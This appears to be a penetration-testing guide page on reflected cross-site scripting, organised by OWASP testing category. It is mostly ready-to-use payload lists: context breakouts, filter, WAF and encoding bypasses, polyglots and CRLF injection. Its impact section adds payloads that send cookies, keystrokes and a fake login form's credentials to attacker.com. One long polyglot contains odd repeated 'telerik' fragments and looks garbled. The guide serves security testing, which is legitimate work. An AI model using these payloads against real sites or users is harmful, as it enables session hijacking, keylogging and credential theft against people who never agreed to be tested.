# Reflected Cross-Site Scripting (XSS)

> **OWASP Mapping:** WSTG-INPV-01 — Testing for Reflected Cross-Site Scripting
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-79
> **Detection Risk:** High
> **Impact Risk:** Medium

---

## Strategic Overview

Reflected XSS occurs when user-supplied input is immediately returned in the HTTP response without proper sanitization or encoding. Unlike stored XSS, reflected payloads require the victim to click a crafted link or submit a manipulated form. The attack surface is vast — any parameter echoed in the response is a candidate. Despite being well-understood, reflected XSS remains prevalent because developers often focus sanitization on form fields while neglecting query parameters, headers, and URL fragments processed server-side.

The delivery requirement is the primary limitation: an attacker must trick the victim into visiting a URL containing the payload. This is typically achieved through phishing emails, social media links, or embedding the URL in an attacker-controlled page via an iframe or redirect.

## Technical Deep-Dive

### Testing Methodology

The systematic approach to finding reflected XSS follows four steps:

1. **Inject a unique canary string** — Use a distinctive, non-malicious string (e.g., `x8k3m9z`) in every input parameter
2. **Find the reflection** — Search the response body for the canary to identify where and how input is reflected
3. **Determine the injection context** — Analyze the surrounding HTML/JS to understand what characters are needed to break out
4. **Craft a context-appropriate payload** — Build the minimal payload that achieves execution in that context

### Context-Aware Payload Crafting

#### HTML Body Context

When input is reflected directly in the HTML body between tags:

```html
<!-- Reflection point -->
<p>Search results for: USER_INPUT</p>
```

Standard payloads:

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
<body onload=alert(document.domain)>
<details open ontoggle=alert(document.domain)>
<marquee onstart=alert(document.domain)>
<video src=x onerror=alert(document.domain)>
<audio src=x onerror=alert(document.domain)>
<input onfocus=alert(document.domain) autofocus>
<iframe onload=alert(document.domain)>
```

#### HTML Attribute Context

When input lands inside an HTML attribute value:

```html
<input type="text" value="USER_INPUT">
```

Break out of the attribute, then inject:

```html
" onfocus="alert(document.domain)" autofocus="
" onmouseover="alert(document.domain)" style="position:fixed;top:0;left:0;width:100%;height:100%
"><svg onload=alert(document.domain)>
" accesskey="x" onclick="alert(document.domain)" x="
```

When inside an event handler attribute:

```html
<div onclick="doSomething('USER_INPUT')">
```

Payloads:

```
');alert(document.domain);//
&apos;);alert(document.domain);//
```

#### JavaScript String Context

When input is embedded in a JavaScript string:

```javascript
var search = 'USER_INPUT';
```

Payloads:

```javascript
';alert(document.domain);//
\';alert(document.domain);//
</script><script>alert(document.domain)</script>
'-alert(document.domain)-'
'+alert(document.domain)+'
```

When backslash escaping is applied but single quotes are not escaped:

```javascript
\\';alert(document.domain);//
```

When inside a template literal:

```javascript
var msg = `Hello USER_INPUT`;
// Payload:
${alert(document.domain)}
```

#### URL Context

When input is reflected in a URL attribute:

```html
<a href="USER_INPUT">Click</a>
```

Payloads:

```
javascript:alert(document.domain)
javascript:alert(document.domain)//http://
data:text/html,<script>alert(document.domain)</script>
```

When reflected in an `href` with a path prefix:

```html
<a href="/page?redirect=USER_INPUT">
```

```
javascript:alert(document.domain)
```

### Filter Bypass Techniques

#### Case Variation

```html
<ScRiPt>alert(document.domain)</ScRiPt>
<IMG SRC=x ONERROR=alert(document.domain)>
```

#### Encoding Bypass

HTML entity encoding:

```html
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)">click</a>
```

URL encoding (double encoding if the server decodes twice):

```
%3Cscript%3Ealert(1)%3C/script%3E
%253Cscript%253Ealert(1)%253C/script%253E
```

Unicode escapes in JavaScript context:

```javascript
\u0061lert(document.domain)
```

#### Tag and Event Alternatives

When common tags are blocked:

```html
<details open ontoggle=alert(1)>
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<xss onpointerrawupdate=alert(1) style=position:fixed;top:0;left:0;width:100%;height:100%>
```

#### Null Byte Injection

Some filters can be bypassed by inserting null bytes:

```html
<scr%00ipt>alert(1)</scr%00ipt>
<img%00 src=x onerror=alert(1)>
```

#### Using Less Common Event Handlers

```html
<img src=x onerror=alert(1)>
<body onpageshow=alert(1)>
<input onpaste=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<xss onafterscriptexecute=alert(1)><script>1</script>
```

### Browser-Specific Behaviors

- **Chrome/Edge**: Block `javascript:` in URL bar but allow it in `href` attributes. Strict about MIME type enforcement.
- **Firefox**: Supports `onafterscriptexecute` and `onbeforescriptexecute` events unique to Firefox.
- **Safari**: Has historically had weaker XSS protections. Some payloads using `<style>` `@import` work only in Safari.

### Payload Refinement for Impact

Basic PoC payloads like `alert(1)` are fine for detection, but demonstrating impact requires more:

```javascript
// Cookie theft
<script>fetch('https://attacker.com/?c='+document.cookie)</script>

// Session hijacking
<img src=x onerror="fetch('https://attacker.com/steal?cookie='+document.cookie)">

// Keylogging
<script>document.onkeypress=function(e){fetch('https://attacker.com/log?k='+e.key)}</script>

// Credential phishing (inject fake login form)
<script>
document.body.innerHTML='<h2>Session Expired</h2><form action=https://attacker.com/phish method=POST><input name=user placeholder=Username><input name=pass type=password placeholder=Password><button>Login</button></form>';
</script>
```

### Burp Suite Workflow

1. **Scanner**: Run active scan on all parameters. Burp's reflected XSS checks test multiple contexts automatically.
2. **Repeater**: When a reflection is found, use Repeater to manually test context breakout. Toggle "Render" to see if the payload fires.
3. **Intruder**: Load an XSS payload list (e.g., from PortSwigger's XSS cheat sheet) into Intruder. Set the injection point and run with "Grep - Match" rules to identify which payloads are reflected unfiltered.
4. **Match and Replace**: Add a rule to automatically append XSS canaries to parameters during browsing for passive discovery.

### Identifying Reflection in Headers

Reflected XSS can also occur via HTTP headers reflected in error pages:

```
GET / HTTP/1.1
Host: target.com
X-Forwarded-For: <script>alert(1)</script>
Referer: <script>alert(1)</script>
User-Agent: <script>alert(1)</script>
```

Check custom error pages (403, 404, 500) that might reflect header values.

### Polyglot Payloads

Payloads that work across multiple contexts without knowing the exact injection context:

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%%0telerik0telerik11telerik/telerik/oNcliCk=alert()//</stYle/</telerik/</titLe/</telerik/</sVg/</sCript/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

"><img src=x onerror=alert(1)>"><svg/onload=alert(1)>'><img src=x onerror=alert(1)>

';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>
```

Shorter polyglots for length-restricted inputs:

```
'"><svg/onload=alert(1)>
"><img src=x onerror=alert(1)>
'-alert(1)-'
```

### WAF Bypass Techniques

When web application firewalls block standard payloads:

```html
<!-- Using HTML entities in event handlers -->
<img src=x onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;">

<!-- Using JavaScript template literals -->
<script>alert`1`</script>

<!-- Using constructor chains -->
<img src=x onerror="window['al'+'ert'](1)">
<img src=x onerror="self[atob('YWxlcnQ=')](1)">

<!-- Using throw with onerror handler -->
<img src=x onerror="throw'=alert\x281\x29'">
<svg onload="window.onerror=eval;throw'=alert\x281\x29'">

<!-- Using top/parent/self references -->
<img src=x onerror="top['al\x65rt'](1)">

<!-- Using object destructuring -->
<img src=x onerror="{a]alert(1)}">

<!-- Bypassing keyword filters with comment injection -->
<script>al/**/ert(1)</script>

<!-- Using SVG animate for delayed execution -->
<svg><animate onbegin="alert(1)" attributeName="x" dur="1s">

<!-- Double URL encoding when server decodes twice -->
%253Csvg%2520onload%253Dalert(1)%253E
```

### Reflected XSS in Non-Standard Locations

#### HTTP Response Splitting

When headers are reflected without sanitization:

```
GET /page HTTP/1.1
Host: target.com

Response:
HTTP/1.1 302 Found
Location: /redirect?url=USER_INPUT
```

Inject CRLF to add HTML body:

```
/redirect?url=%0d%0a%0d%0a<script>alert(1)</script>
```

#### Error Page Reflection

Custom error pages often reflect the requested URL or parameters:

```
GET /nonexistent<script>alert(1)</script> HTTP/1.1
GET /page?error=<script>alert(1)</script> HTTP/1.1
```

Test 403, 404, 500, and other error status pages.

#### Reflected XSS in JSON Responses

When JSON responses are rendered as HTML due to missing Content-Type or MIME sniffing:

```
GET /api/search?q=<script>alert(1)</script> HTTP/1.1

Response:
{"results": [], "query": "<script>alert(1)</script>"}
```

This works if:
- `Content-Type: application/json` is missing
- The response is rendered directly in the browser (not consumed by JavaScript)
- MIME sniffing interprets the response as HTML

### Chained Attacks

Reflected XSS can be chained with other vulnerabilities for greater impact:

| Chain | Impact |
|---|---|
| Reflected XSS + CSRF token theft | Bypass CSRF protections |
| Reflected XSS + OAuth token theft | Account takeover via token capture |
| Reflected XSS + Admin panel access | Privilege escalation |
| Reflected XSS + internal network scanning | SSRF-like capability from victim browser |
| Reflected XSS + WebSocket hijacking | Persistent access via hijacked WebSocket |
| Reflected XSS + DOM manipulation | Phishing with legitimate domain |

## Detection & Mitigation Awareness

Server-side mitigations that testers encounter:

- **Output encoding**: Context-aware encoding (HTML entity, JavaScript, URL encoding). Test if encoding is applied consistently across all contexts.
- **Input validation**: Allowlist-based validation is harder to bypass than blocklists. Test for gaps in validation scope.
- **Content Security Policy**: CSP can prevent inline script execution. See csp-bypass.md for bypass techniques.
- **WAF rules**: Web Application Firewalls may block common payloads. Use encoding, obfuscation, and uncommon tags/events to bypass.
- **HTTPOnly cookies**: Prevent cookie theft via `document.cookie` but do not prevent other XSS impacts (phishing, keylogging, CSRF).

Detection indicators from a defender's perspective:

- Unusual characters in URL parameters (`<`, `>`, `"`, `'`, `(`, `)`)
- Known XSS payload patterns in request logs
- CSP violation reports indicating blocked inline scripts

## Cross-References

- [Payload Mutation and WAF Evasion](../13-waf-and-filter-evasion/payload-mutation.md) — Advanced encoding and filter bypass
- [CSP Bypass](csp-bypass.md) — Bypassing Content Security Policy protections
- [Stored XSS](xss-stored.md) — Persistent XSS variant
- [DOM XSS](xss-dom.md) — Client-side JavaScript XSS variant

## References

- OWASP Testing Guide: Testing for Reflected XSS (WSTG-INPV-01)
- PortSwigger XSS Cheat Sheet: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
- CWE-79: Improper Neutralization of Input During Web Page Generation
- OWASP XSS Prevention Cheat Sheet
- PortSwigger Web Security Academy: Reflected XSS Labs
